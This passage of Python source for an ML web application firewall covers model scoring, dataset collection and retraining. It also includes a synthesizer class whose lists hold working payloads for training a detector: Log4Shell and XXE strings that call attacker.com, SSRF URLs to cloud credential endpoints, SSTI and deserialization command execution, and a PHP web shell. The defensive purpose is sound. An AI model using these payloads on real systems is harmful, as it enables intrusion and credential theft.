        if self.isolation_forest is not None and self.weights.get('isolation_forest', 0) > 0:
            if_score = -self.isolation_forest.decision_function(features_scaled)[0]
            if_normalized = (if_score + 0.5) / 1.0
            if_normalized = max(0, min(1, if_normalized))
            model_scores['isolation_forest'] = float(if_normalized)
        
        # Random Forest
        rf_proba = self.random_forest.predict_proba(features_scaled)[0][1]
        model_scores['random_forest'] = float(rf_proba)
        
        # Gradient Boosting
        gb_proba = self.gradient_boosting.predict_proba(features_scaled)[0][1]
        model_scores['gradient_boosting'] = float(gb_proba)
        
        # Ensemble score
        attack_score = self._ensemble_predict_proba(features_scaled)[0]
        attack_score = max(0, min(1, attack_score))  # Clamp to 0-1
        
        # Determine attack type based on features
        attack_type = self._determine_attack_type(features)
        
        return {
            'is_attack': attack_score >= self.attack_threshold,
            'attack_score': float(attack_score),
            'model_scores': model_scores,
            'attack_type': attack_type if attack_score >= self.attack_threshold else None
        }
    
    def _is_obviously_safe(self, url: str, body: str, method: str) -> bool:
        """Skip ML only for provably harmless requests (health checks, static assets).
        Everything else goes through ML. Deliberately conservative: false negatives
        (missed attacks) are more dangerous than running ML on a .png request.
        The complex heuristics that were here before were a bypass risk — removed."""
        # Internal probes never contain payloads
        if url:
            path = urlparse(url).path.lower()
            if path in {'/health', '/healthz', '/ready', '/readiness',
                        '/liveness', '/ping', '/metrics', '/favicon.ico'}:
                return True

        # Static assets with no query string and no body are safe
        if url and '?' not in url and not body:
            _SAFE_EXTS = {'.css', '.js', '.png', '.jpg', '.jpeg', '.gif',
                          '.ico', '.svg', '.woff', '.woff2', '.ttf', '.eot',
                          '.map', '.webp', '.avif', '.pdf', '.mp4', '.mp3'}
            path = urlparse(url).path.lower()
            if any(path.endswith(ext) for ext in _SAFE_EXTS):
                return True

        return False

    def _determine_attack_type(self, features: np.ndarray) -> str:
        """Determine likely attack type based on feature values."""
        # Feature indices based on FeatureExtractor
        sql_idx = 14  # sql_keyword_count
        xss_idx = 15  # xss_keyword_count
        cmd_idx = 16  # cmd_keyword_count
        path_idx = 17  # path_traversal_count
        ssrf_idx = 18  # ssrf_keyword_count
        
        scores = {
            'sqli': features[sql_idx],
            'xss': features[xss_idx],
            'cmdi': features[cmd_idx],
            'path_traversal': features[path_idx],
            'ssrf': features[ssrf_idx]
        }
        
        max_type = max(scores, key=scores.get)
        if scores[max_type] > 0:
            return max_type
        
        # Check other indicators
        if features[6] > 20:  # High special char count
            return 'injection'
        if features[8] > 50:  # High dangerous char score
            return 'suspicious'
        
        return 'anomaly'
    
    # ── Dataset collection ────────────────────────────────────────────────────

    def collect_sample(self, url: str, body: str, headers: Dict,
                       method: str, label: int, reason: str = None) -> None:
        """Store a labeled HTTP request sample for future training.

        label: 0 = normal/FP, 1 = confirmed attack
        """
        try:
            features = self.feature_extractor.extract_features(
                url or "", body or "", headers or {}, method or "GET"
            )
            sample = {
                "features": features.tolist(),
                "label": label,
                "reason": reason,
                "timestamp": time.time(),
            }
            do_autosave = False
            do_retrain = False
            with self._dataset_lock:
                self._dataset.append(sample)
                if len(self._dataset) > self._dataset_max_size:
                    self._dataset = self._dataset[self._dataset_max_size // 10:]
                n = len(self._dataset)
                # Auto-save every _AUTOSAVE_EVERY samples to survive pod restarts
                if self._autosave_path and n % self._AUTOSAVE_EVERY == 0:
                    do_autosave = True
                # Auto-retrain: first trigger at 500, then every 1000 thereafter.
                # Mirrors Wallarm's "re-evaluate model" after enough new labeled data.
                # Only triggers when both classes are represented.
                attacks = sum(s["label"] for s in self._dataset)
                normals = n - attacks
                if ((n == 500 or (n > 500 and n % 1000 == 0))
                        and attacks >= 50 and normals >= 50
                        and self._autosave_path and self.is_trained):
                    do_retrain = True

            if do_autosave and not do_retrain:
                t = threading.Thread(
                    target=self.save_dataset, args=(self._autosave_path,), daemon=True
                )
                t.start()
            if do_retrain:
                # Guard against concurrent retrains (B2 hardening)
                with self._retrain_lock:
                    if self._retrain_in_progress:
                        log.info("Auto-retrain skipped: another retrain is in progress")
                    else:
                        self._retrain_in_progress = True
                        t = threading.Thread(
                            target=self._auto_retrain, daemon=True
                        )
                        t.start()
        except Exception as exc:
            log.debug("collect_sample failed: %s", exc)

    def _auto_retrain(self) -> None:
        """Background retrain triggered automatically after enough new labeled data.
        Saves the model to _model_save_path (PKL) and the dataset to
        _autosave_path (JSONL). Both paths must be distinct files — see B2."""
        try:
            log.info("Auto-retrain triggered (dataset milestone reached)")
            # Train and save model to its dedicated PKL path
            model_path = self._model_save_path or None
            result = self.train_from_dataset(model_path)
            if result.get("ok"):
                f1 = result.get('models', {}).get('ensemble', {}).get('f1', None)
                f1_str = f"{f1:.4f}" if isinstance(f1, (int, float)) else "?"
                log.info(
                    "Auto-retrain complete — F1=%s, samples=%s, model=%s",
                    f1_str, result.get("samples_total", "?"), model_path or "(in-memory)"
                )
                # Persist the dataset snapshot to its own JSONL path
                if self._autosave_path:
                    self.save_dataset(self._autosave_path)
            else:
                log.warning(f"Auto-retrain failed: {result.get('error')}")
        except Exception as exc:
            log.error(f"Auto-retrain error: {exc}")
        finally:
            with self._retrain_lock:
                self._retrain_in_progress = False

    def get_dataset_stats(self) -> Dict[str, Any]:
        """Return counts and class distribution of the collected dataset."""
        with self._dataset_lock:
            total = len(self._dataset)
            if total == 0:
                return {"total": 0, "normal": 0, "attack": 0, "attack_ratio": 0.0,
                        "oldest_ts": None, "newest_ts": None}
            attacks = sum(s["label"] for s in self._dataset)
            timestamps = [s["timestamp"] for s in self._dataset]
            return {
                "total": total,
                "normal": total - attacks,
                "attack": attacks,
                "attack_ratio": round(attacks / total, 4),
                "oldest_ts": min(timestamps),
                "newest_ts": max(timestamps),
            }

    def train_from_dataset(self, save_path: str = None) -> Dict[str, Any]:
        """Train the ensemble from collected traffic samples, mixed with baseline.

        Industry practice (Wallarm / Imperva / F5):
        - New labeled traffic samples are the primary signal
        - Baseline snapshot anchors the model so calling retrain with ~200 feedback
          samples doesn't lose the broad coverage from the initial 45K-sample train
        - Baseline weight decreases automatically as the feedback buffer grows:
          at 200 feedback samples → baseline_ratio=5× → 1000 baseline samples mixed in
          at 2000 feedback samples → baseline_ratio=5× → 10K baseline samples mixed in
          at 10K+ feedback samples → real traffic dominates, baseline is small minority
        """
        with self._dataset_lock:
            snapshot = list(self._dataset)

        if len(snapshot) < 50:
            return {"ok": False,
                    "error": f"Need at least 50 labeled samples, have {len(snapshot)}"}

        X_new = np.array([s["features"] for s in snapshot], dtype=np.float32)
        y_new = np.array([s["label"] for s in snapshot], dtype=np.int32)

        attacks = int(np.sum(y_new))
        normals = int(np.sum(y_new == 0))
        if attacks < 5 or normals < 5:
            return {"ok": False,
                    "error": f"Need ≥5 samples per class — have {normals} normal, {attacks} attack"}

        # Mix in baseline to anchor knowledge from initial broad training
        if self._X_baseline is not None and self._y_baseline is not None:
            n_base = min(
                int(len(X_new) * self._BASELINE_RATIO),
                len(self._X_baseline),
            )
            rng = np.random.default_rng(42)
            idx = rng.choice(len(self._X_baseline), n_base, replace=False)
            X_combined = np.vstack([self._X_baseline[idx], X_new])
            y_combined = np.concatenate([self._y_baseline[idx], y_new])
            log.info(
                f"train_from_dataset: {len(X_new)} feedback + {n_base} baseline "
                f"= {len(X_combined)} total samples"
            )
        else:
            X_combined = X_new
            y_combined = y_new
            log.info(
                f"train_from_dataset: {len(X_new)} feedback samples (no baseline yet)"
            )

        result = self.train(X_combined, y_combined)

        if save_path and result.get("ok"):
            self.save(save_path)

        return result

    def save_dataset(self, path: str) -> bool:
        """Persist the labeled dataset to a JSONL file."""
        try:
            dir_ = os.path.dirname(path)
            if dir_:
                os.makedirs(dir_, exist_ok=True)
            with self._dataset_lock:
                snapshot = list(self._dataset)
            with open(path, "w", encoding="utf-8") as fh:
                for s in snapshot:
                    fh.write(json.dumps(
                        {"features": s["features"], "label": s["label"],
                         "reason": s.get("reason"), "timestamp": s.get("timestamp")}
                    ) + "\n")
            log.info("Dataset saved: %d samples → %s", len(snapshot), path)
            return True
        except Exception as exc:
            log.error("save_dataset failed: %s", exc)
            return False

    def load_dataset(self, path: str) -> int:
        """Load a previously saved JSONL dataset into memory."""
        self._autosave_path = path  # remember path for auto-save in collect_sample()
        if not os.path.exists(path):
            return 0
        try:
            loaded = []
            with open(path, "r", encoding="utf-8") as fh:
                for line in fh:
                    line = line.strip()
                    if line:
                        loaded.append(json.loads(line))
            with self._dataset_lock:
                self._dataset = loaded[-self._dataset_max_size:]
            log.info("Dataset loaded: %d samples from %s", len(self._dataset), path)
            return len(self._dataset)
        except Exception as exc:
            log.error("load_dataset failed: %s", exc)
            return 0

    def clear_dataset(self) -> int:
        """Clear the in-memory dataset. Returns number of samples removed."""
        with self._dataset_lock:
            n = len(self._dataset)
            self._dataset = []
        return n

    # ── Model persistence ─────────────────────────────────────────────────────

    def save(self, path: str) -> bool:
        """Save all models to disk (atomic write to prevent corruption)."""
        try:
            dir_ = os.path.dirname(path)
            if dir_:
                os.makedirs(dir_, exist_ok=True)
            data = {
                'scaler': self.scaler,
                'isolation_forest': self.isolation_forest,
                'random_forest': self.random_forest,
                'gradient_boosting': self.gradient_boosting,
                'weights': self.weights,
                'attack_threshold': self.attack_threshold,
                'is_trained': self.is_trained,
                'training_stats': self.training_stats,
                'lifecycle_mode': self.lifecycle_mode,
                'last_trained_at': self.last_trained_at,
                # Baseline snapshot for incremental retrain (Wallarm/F5-style)
                'X_baseline': self._X_baseline,
                'y_baseline': self._y_baseline,
            }
            # FIX v8.26: Atomic write — write to .tmp then os.replace() to prevent
            # corruption if the process crashes mid-serialization.
            tmp_path = path + ".tmp"
            if joblib is not None:
                joblib.dump(data, tmp_path)
            else:
                with open(tmp_path, 'wb') as f:
                    pickle.dump(data, f)
                    f.flush()
                    os.fsync(f.fileno())
            os.replace(tmp_path, path)
            log.info(f"Models saved to {path}")
            return True
        except Exception as e:
            log.error(f"Failed to save models: {e}")
            # Clean up temp file if it exists
            try:
                if os.path.exists(path + ".tmp"):
                    os.unlink(path + ".tmp")
            except OSError:
                pass
            return False
    
    def load(self, path: str) -> bool:
        """Load all models from disk. Also remembers `path` as the model save
        location so auto-retrain can persist updates to the same file (B2)."""
        # Always remember the path so future auto-retrains can persist back here,
        # even if the file does not exist yet (cold start scenario).
        self._model_save_path = path
        if not os.path.exists(path):
            return False
        try:
            if joblib is not None:
                data = joblib.load(path)
            else:
                with open(path, 'rb') as f:
                    data = pickle.load(f)

            self.scaler = data.get('scaler')
            self.isolation_forest = data.get('isolation_forest')
            self.random_forest = data.get('random_forest')
            self.gradient_boosting = data.get('gradient_boosting')
            self.weights = data.get('weights', self.weights)
            self.attack_threshold = data.get('attack_threshold', 0.65)
            self.is_trained = data.get('is_trained', False)
            self.training_stats = data.get('training_stats', {})
            self.lifecycle_mode = data.get('lifecycle_mode', self.lifecycle_mode)
            self.last_trained_at = data.get('last_trained_at', None)
            self._X_baseline = data.get('X_baseline', None)
            self._y_baseline = data.get('y_baseline', None)

            log.info(f"Models loaded from {path}")
            return True
        except Exception as e:
            log.error(f"Failed to load models: {e}")
            return False


# ==================== MODERN ATTACK SYNTHESIZER ====================

class ModernAttackSynthesizer:
    """
    Generate synthetic training samples for attack types not covered by CSIC 2010.
    Covers: SSRF, NoSQL injection, SSTI, Log4Shell, XXE, prototype pollution,
    HTTP response splitting, JWT bypass, open redirect, GraphQL injection,
    deserialization, RFI/LFI.
    """

    # --- Attack templates -----------------------------------------------------------

    _SSRF_URLS = [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://100.100.100.200/latest/meta-data/",
        "http://192.168.0.1/admin",
        "http://10.0.0.1/internal",
        "http://localhost/admin",
        "http://127.0.0.1:6379/",
        "http://127.0.0.1:27017/",
        "http://0.0.0.0:8080/",
        "gopher://127.0.0.1:6379/_FLUSHALL",
        "gopher://localhost:25/_EHLO%20attacker.com",
        "file:///etc/passwd",
        "file:///etc/shadow",
        "file:///proc/self/environ",
        "dict://localhost:6379/info",
        "ftp://internal.corp.com/secret.txt",
        "ldap://attacker.com/a",
        "http://[::1]:22/",
        "http://2130706433/admin",  # 127.0.0.1 decimal
    ]

    _NOSQL_PAYLOADS = [
        '{"username": {"$ne": null}, "password": {"$ne": null}}',
        '{"username": {"$gt": ""}, "password": {"$gt": ""}}',
        '{"$where": "this.password.length > 0"}',
        '{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}',
        '{"username": {"$in": ["admin", "root", "administrator"]}}',
        '{"$or": [{"username": "admin"}, {"username": "root"}]}',
        '{"username": {"$exists": true}, "password": {"$exists": true}}',
        "username[$ne]=invalid&password[$ne]=invalid",
        "username[$gt]=&password[$gt]=",
        "username[$regex]=.*&password[$regex]=.*",
        "user[id][$ne]=0",
        '{"username": "admin", "password": {"$gt": ""}}',
    ]

    _SSTI_PAYLOADS = [
        "{{7*7}}",
        "{{7*'7'}}",
        "${7*7}",
        "#{7*7}",
        "<%= 7*7 %>",
        "{{config}}",
        "{{self.__dict__}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "${__import__('os').popen('id').read()}",
        "{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__ == 'catch_warnings' %}{{c()._module.__builtins__['__import__']('os').popen('id').read()}}{% endif %}{% endfor %}",
        "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
        "*{7*7}",
        "@{7*7}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
    ]

    _LOG4SHELL_PAYLOADS = [
        "${jndi:ldap://attacker.com/a}",
        "${jndi:rmi://attacker.com/a}",
        "${jndi:dns://attacker.com/a}",
        "${jndi:ldaps://attacker.com/a}",
        "${${lower:j}ndi:${lower:l}dap://attacker.com/a}",
        "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attacker.com/a}",
        "${${upper:j}ndi:ldap://attacker.com/a}",
        "${j${::-n}di:ldap://attacker.com/a}",
        "${${env:NaN:-j}ndi:ldap://attacker.com/a}",
        "X-Api-Version: ${jndi:ldap://attacker.com/a}",
    ]

    _XXE_PAYLOADS = [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/xxe">]><root>&xxe;</root>',
        '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]><test/>',
        '<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "file:///etc/shadow">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]>',
    ]

    _PROTO_POLLUTION_PAYLOADS = [
        '{"__proto__": {"isAdmin": true}}',
        '{"constructor": {"prototype": {"isAdmin": true}}}',
        '{"__proto__": {"polluted": "yes"}}',
        '__proto__[isAdmin]=true',
        'constructor[prototype][isAdmin]=true',
        '{"__proto__": {"toString": "hacked"}}',
        '{"a": {"__proto__": {"b": "polluted"}}}',
    ]

    _OPEN_REDIRECT_PAYLOADS = [
        "//attacker.com",
        "//attacker.com/",
        "///attacker.com",
        "////attacker.com",
        "/\\attacker.com",
        "http://attacker.com",
        "https://attacker.com/",
        "javascript:alert(1)",
        "%2F%2Fattacker.com",
        "/%09/attacker.com",
        "/;@attacker.com",
        "http:attacker.com",
    ]

    _GRAPHQL_PAYLOADS = [
        '{"query": "{ __schema { types { name } } }"}',
        '{"query": "{ __type(name: \\"User\\") { fields { name } } }"}',
        '{"query": "query { users { id email password } }"}',
        '{"query": "mutation { deleteUser(id: 1) { success } }"}',
        '{"query": "{ __schema { queryType { fields { name } } } }"}',
        "query={__schema{types{name,fields{name,args{name,description,type{name,kind,ofType{name,kind}}}}}}}",
        '{"query": "{ user(id: 1) { creditCard { number cvv } } }"}',
    ]

    _DESERIAL_PAYLOADS = [
        "rO0ABXNyABNqYXZhLnV0aWwuQXJyYXlMaXN0",  # Java serialized base64 prefix
        "O:8:\"stdClass\":1:{s:5:\"field\";s:4:\"data\";}",  # PHP serialized
        "__import__('subprocess').check_output(['id'])",
        "!!python/object/apply:os.system ['id']",
        "- !!python/object/apply:os.system ['id']",
        "!!python/object/new:type [z, !!python/tuple [], {\"extend\": !!python/name:exec }]",
    ]

    _RFI_LFI_PAYLOADS = [
        "php://filter/convert.base64-encode/resource=index.php",
        "php://input",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",
        "http://attacker.com/shell.txt",
        "https://attacker.com/malware.php",
        "ftp://attacker.com/shell.php",
        "/var/log/apache2/access.log",
        "/proc/self/fd/0",
        "zip://shell.zip#shell.php",
        "phar://shell.phar/shell.php",
    ]

    _RESPONSE_SPLIT_PAYLOADS = [
        "value%0d%0aSet-Cookie:evil=injected",
        "value\r\nSet-Cookie: evil=injected",
        "param%0aContent-Length:%200%0a%0aHTTP/1.1%20200%20OK",
        "header\r\n\r\n<script>alert(1)</script>",
    ]

    _JWT_BYPASS_PAYLOADS = [
        'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhZG1pbiI6dHJ1ZX0.',  # alg:none
        'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJhZG1pbiI6dHJ1ZX0.AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA',
        'Bearer eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ.',
        'eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJhZG1pbiI6dHJ1ZX0.',
    ]

    # --- Modern normal traffic samples -----------------------------------------------

    _MODERN_NORMAL_PATTERNS = [
        # ── Simple GETs ───────────────────────────────────────────────────────────────
        ('GET', '/products?id=123&category=electronics', '', {}),
        ('GET', '/products?id=456', '', {}),
        ('GET', '/products?id=789&sort=price', '', {}),
        ('GET', '/user?id=42', '', {}),
        ('GET', '/user?id=7&format=json', '', {}),
        ('GET', '/items?page=1&per_page=20', '', {}),
        ('GET', '/items?page=2&per_page=20', '', {}),
        ('GET', '/catalogue?lang=en&currency=usd', '', {}),
        ('GET', '/catalogue?lang=fr', '', {}),
        ('GET', '/index', '', {}),
        ('GET', '/', '', {}),
        ('GET', '/about', '', {}),
        ('GET', '/contact', '', {}),
        ('GET', '/faq', '', {}),
        ('GET', '/sitemap.xml', '', {}),
        ('GET', '/robots.txt', '', {}),
        # ── Simple POST ───────────────────────────────────────────────────────────────
        ('POST', '/login', 'username=alice&password=correcthorse', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/login', 'username=bob&password=staple123', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/search', 'q=laptop+computer&category=electronics', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/search', 'q=running+shoes', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/contact', 'name=John&email=john%40example.com&message=Hello', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/register', 'username=charlie&email=charlie%40example.com&password=abc123', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/checkout', 'item_id=99&quantity=2&coupon=SAVE10', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/comment', 'post_id=5&text=Great+article&author=Dave', {'Content-Type': 'application/x-www-form-urlencoded'}),
        # ── Static assets ─────────────────────────────────────────────────────────────
        ('GET', '/static/css/style.css', '', {}),
        ('GET', '/static/js/app.js', '', {}),
        ('GET', '/images/logo.png', '', {}),
        ('GET', '/favicon.ico', '', {}),
        # ── Ecommerce ─────────────────────────────────────────────────────────────────
        ('GET', '/cart?user_id=123', '', {}),
        ('GET', '/order?order_id=456&status=pending', '', {}),
        ('GET', '/wishlist?user_id=789', '', {}),
        ('GET', '/product/detail?sku=ABC123&color=blue', '', {}),
        ('GET', '/category/shoes?size=42&brand=nike', '', {}),
        ('POST', '/cart/add', 'product_id=100&qty=1', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/cart/remove', 'product_id=100', {'Content-Type': 'application/x-www-form-urlencoded'}),
        # ── Blog/CMS ──────────────────────────────────────────────────────────────────
        ('GET', '/blog?page=1', '', {}),
        ('GET', '/blog/post?id=12&slug=hello-world', '', {}),
        ('GET', '/tags?tag=python', '', {}),
        ('GET', '/author?id=3', '', {}),
        # ── Account ───────────────────────────────────────────────────────────────────
        ('GET', '/profile?user_id=42', '', {}),
        ('POST', '/profile/update', 'name=Alice+Smith&bio=Developer', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('GET', '/notifications?user_id=42&unread=true', '', {}),
        # ── REST API pagination / sort ────────────────────────────────────────────────
        ('GET', '/api/v1/users?page=1&limit=20&sort=created_at', '', {}),
        ('GET', '/api/v2/users?page=2&limit=50&sort=name&order=asc', '', {}),
        ('GET', '/api/v1/products?page=1&limit=20&sort=price&order=asc', '', {}),
        ('GET', '/api/v1/products?page=2&limit=20&sort=price&order=desc', '', {}),
        ('GET', '/api/v1/orders?page=1&limit=20&sort=created_at&order=desc', '', {}),
        ('GET', '/api/v2/orders?page=2&limit=20&sort=date', '', {}),
        ('GET', '/api/v1/users?page=3&limit=50&active=true', '', {}),
        ('GET', '/api/v1/transactions?page=1&limit=10&status=completed', '', {}),
        ('GET', '/api/v1/events?page=1&per_page=25&type=click', '', {}),
        ('GET', '/api/v1/products?category=electronics&brand=apple&in_stock=true', '', {}),
        ('GET', '/api/v1/users/42/orders?status=pending', '', {}),
        ('GET', '/api/v1/analytics?metric=pageviews&period=7d&breakdown=country', '', {}),
        ('GET', '/api/v1/notifications?user_id=42&unread=true&limit=10', '', {}),
        ('GET', '/api/v1/logs?level=error&from=2024-01-01&to=2024-12-31&limit=50', '', {}),
        ('GET', '/api/v1/reports?group_by=month&metric=revenue&currency=USD', '', {}),
        # ── REST API with filter operators (>, >=, <, <=) — common FP source ──────────
        ('GET', '/api/v1/products?min_price=100&max_price=2000&rating_min=4', '', {}),
        ('GET', '/products?price_min=50&price_max=500&in_stock=true&page=1', '', {}),
        ('GET', '/api/v1/logs?page=1&per_page=50&level=error', '', {}),
        ('GET', '/api/v1/products?category=electronics&min_price=500&max_price=1500', '', {}),
        ('GET', '/api/v1/items?min_rating=4&max_price=200&available=true', '', {}),
        ('GET', '/products?brand_ids=1,2,3&color=blue&size=M', '', {}),
        ('GET', '/shop/products?brand[]=apple&brand[]=samsung&page=1', '', {}),
        # ── OAuth / auth flows — common FP source ─────────────────────────────────────
        ('GET', '/oauth/authorize?response_type=code&client_id=app123&scope=read+write&state=xyz', '', {}),
        ('GET', '/oauth/authorize?response_type=code&client_id=abc&redirect_uri=https%3A%2F%2Fapp.example.com%2Fcallback&scope=openid+profile&state=random', '', {}),
        ('POST', '/oauth/token', 'grant_type=authorization_code&code=auth_code_abc&client_id=app123&client_secret=secret', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/oauth/token', 'grant_type=refresh_token&refresh_token=rt_xyz789&client_id=app123', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/oauth/token', 'grant_type=client_credentials&client_id=svc_abc&client_secret=svc_secret', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/auth/forgot-password', '{"email": "user@example.com"}', {'Content-Type': 'application/json'}),
        ('POST', '/auth/reset-password', '{"token": "reset_token_abc123", "new_password": "NewSecure2024"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/2fa/verify', '{"code": "123456", "method": "totp"}', {'Content-Type': 'application/json'}),
        # ── Base64 cursor tokens — common FP source ───────────────────────────────────
        ('GET', '/api/v1/feed?cursor=eyJpZCI6MTIzfQ&limit=10', '', {}),
        ('GET', '/api/v1/items?after=eyJjcmVhdGVkX2F0IjoiMjAyNCJ9&limit=20', '', {}),
        ('GET', '/api/v1/timeline?cursor=dXNlcl8xMjM&page_size=25', '', {}),
        ('GET', '/api/v1/messages?before=bWVzc2FnZV80NTY&limit=50', '', {}),
        # ── Long form submissions — common FP source ──────────────────────────────────
        ('POST', '/checkout', 'first_name=Jean&last_name=Dupont&email=jean%40gmail.com&address=12+rue+de+la+Paix&city=Paris&zip=75001&country=FR', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/checkout', 'first_name=Alice&last_name=Smith&email=alice%40example.com&phone=555-0100&city=London&country=GB&card_last4=1111', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/contact', 'name=Support+Team&message=I+need+help+with+my+order&email=user%40domain.com&subject=Order+issue', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/register', 'username=newuser&password=SecurePass&email=new%40email.com&terms=1&newsletter=1', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/api/v1/survey', 'q1=yes&q2=no&q3=maybe&q4=strongly_agree&q5=disagree&rating=5&recommend=yes&nps=9', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/newsletter', 'email=subscriber%40mail.com&list=weekly&format=html&confirm=yes', {'Content-Type': 'application/x-www-form-urlencoded'}),
        # ── URL-encoded email / special chars in form values — FP source ──────────────
        ('POST', '/api/v1/login', 'username=alice%40company.com&password=P%40ss2024&remember=1', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('POST', '/api/v1/users', 'name=John+Doe&email=john.doe%40corp.org&role=admin&active=true', {'Content-Type': 'application/x-www-form-urlencoded'}),
        ('GET', '/search?q=Tom+%26+Jerry+cartoon&year=1940', '', {}),
        ('GET', '/search?q=C%2B%2B+programming+language&lang=en', '', {}),
        ('GET', '/products?tag=C%23+programming&level=advanced', '', {}),
        ('GET', '/download?file=invoice_2024.pdf&token=dl_token_abc', '', {}),
        ('GET', '/api/v1/export?type=csv&model=users&fields=id,email,created_at&limit=1000', '', {}),
        # ── REST JSON bodies ──────────────────────────────────────────────────────────
        ('POST', '/api/v1/login', '{"email": "user@example.com", "password": "hunter2"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/register', '{"name": "Alice", "email": "alice@example.com", "role": "user"}', {'Content-Type': 'application/json'}),
        ('PUT', '/api/v1/users/42', '{"name": "Bob Updated", "active": true}', {'Content-Type': 'application/json'}),
        ('PUT', '/api/v1/users/42', '{"name": "Bob Updated", "email": "bob@example.com"}', {'Content-Type': 'application/json'}),
        ('PUT', '/api/v1/items/99', '{"quantity": 5, "active": true}', {'Content-Type': 'application/json'}),
        ('PATCH', '/api/v1/orders/123', '{"status": "shipped"}', {'Content-Type': 'application/json'}),
        ('PATCH', '/api/v1/profile', '{"bio": "Developer", "location": "Paris"}', {'Content-Type': 'application/json'}),
        ('PUT', '/api/v1/settings', '{"theme": "dark", "notifications": true, "language": "fr"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/users', '{"name": "Alice", "email": "alice@example.com", "role": "user"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/orders', '{"product_id": 42, "quantity": 2, "address": "123 Main St"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/comments', '{"post_id": 5, "text": "Great article", "author": "Dave"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/payments', '{"amount": 1000, "currency": "usd", "card_token": "tok_visa"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/feedback', '{"rating": 5, "comment": "Excellent service", "category": "support"}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/uploads', '{"filename": "photo.jpg", "size": 204800, "type": "image/jpeg"}', {'Content-Type': 'application/json'}),
        ('DELETE', '/api/v1/sessions/abc123', '', {}),
        ('DELETE', '/api/v1/users/42/sessions', '', {}),
        ('PATCH', '/api/v1/items/99', '{"quantity": 5}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/sessions', '{"email": "user@example.com", "password": "mypassword", "remember": true}', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/events', '[{"event": "click", "page": "/home", "ts": 1704067200}, {"event": "view", "page": "/pricing", "ts": 1704067210}]', {'Content-Type': 'application/json'}),
        ('POST', '/api/v1/analytics', '{"event": "page_view", "url": "/dashboard", "user_id": 123}', {'Content-Type': 'application/json'}),
        # ── GraphQL ───────────────────────────────────────────────────────────────────
        ('POST', '/graphql', '{"query": "{ user(id: 1) { name email } }"}', {'Content-Type': 'application/json'}),
        ('POST', '/graphql', '{"query": "{ products { id name price } }"}', {'Content-Type': 'application/json'}),
        ('POST', '/graphql', '{"query": "{ orders(userId: 42) { id status total } }"}', {'Content-Type': 'application/json'}),
        ('POST', '/graphql', '{"query": "query GetUser($id: ID!) { user(id: $id) { name } }", "variables": {"id": "1"}}', {'Content-Type': 'application/json'}),
        ('POST', '/graphql', '{"query": "mutation { updateUser(id: 1, input: { name: \\"Alice\\" }) { id name } }"}', {'Content-Type': 'application/json'}),
        ('POST', '/graphql', '{"query": "{ viewer { login name email avatarUrl } }"}', {'Content-Type': 'application/json'}),
        # ── Webhooks ──────────────────────────────────────────────────────────────────
        ('POST', '/webhooks/stripe', '{"type": "payment_intent.succeeded", "data": {"object": {"amount": 1000, "currency": "usd"}}}', {'Content-Type': 'application/json'}),
        ('POST', '/webhooks/github', '{"action": "push", "ref": "refs/heads/main", "repository": {"name": "myrepo", "private": false}}', {'Content-Type': 'application/json'}),
        ('POST', '/webhooks/slack', '{"token": "abc123", "event": {"type": "message", "text": "hello world"}}', {'Content-Type': 'application/json'}),
